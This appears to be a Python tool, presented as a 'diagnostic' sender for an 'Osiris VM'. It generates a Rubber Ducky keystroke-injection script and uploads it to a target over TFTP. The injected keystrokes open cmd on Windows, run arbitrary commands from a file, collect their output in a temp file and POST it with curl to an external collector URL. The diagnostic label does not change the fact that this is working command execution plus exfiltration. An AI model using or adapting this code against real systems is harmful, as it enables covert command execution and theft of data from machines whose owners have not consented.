#!/usr/bin/env python3
"""Send diagnostic commands to the Osiris VM through its Ducky/TFTP interface."""

import pathlib
import subprocess
import sys
import time


def main() -> None:
    if len(sys.argv) != 4:
        raise SystemExit("usage: osiris_send.py TARGET_IP COMMANDS_FILE COLLECTOR_URL")
    target, commands_file, collector_url = sys.argv[1:]
    commands = pathlib.Path(commands_file).read_text(encoding="utf-8").splitlines()
    commands = [line for line in commands if line.strip() and not line.startswith("#")]
    payload = ["DELAY 2000", "GUI r", "DELAY 900", "STRING cmd", "ENTER", "DELAY 900"]
    payload += ["STRING echo Diagnostic output > C:\\Windows\\Temp\\out.txt", "ENTER", "DELAY 350"]
    for command in commands:
        payload += [f"STRING {command} >> C:\\Windows\\Temp\\out.txt 2>&1", "ENTER", "DELAY 500"]
    payload += [f"STRING curl.exe -s -X POST --data-binary @C:\\Windows\\Temp\\out.txt {collector_url}", "ENTER"]
    path = pathlib.Path("/tmp/osiris_ducky.txt")
    path.write_text("\n".join(payload) + "\n", encoding="ascii")
    remote_name = f"diag_{int(time.time())}.txt"
    subprocess.run(["tftp", "-v", "-m", "binary", target, "-c", "put", str(path), remote_name], check=True)
    print(f"sent {remote_name}: {len(commands)} commands")


if __name__ == "__main__":
    main()
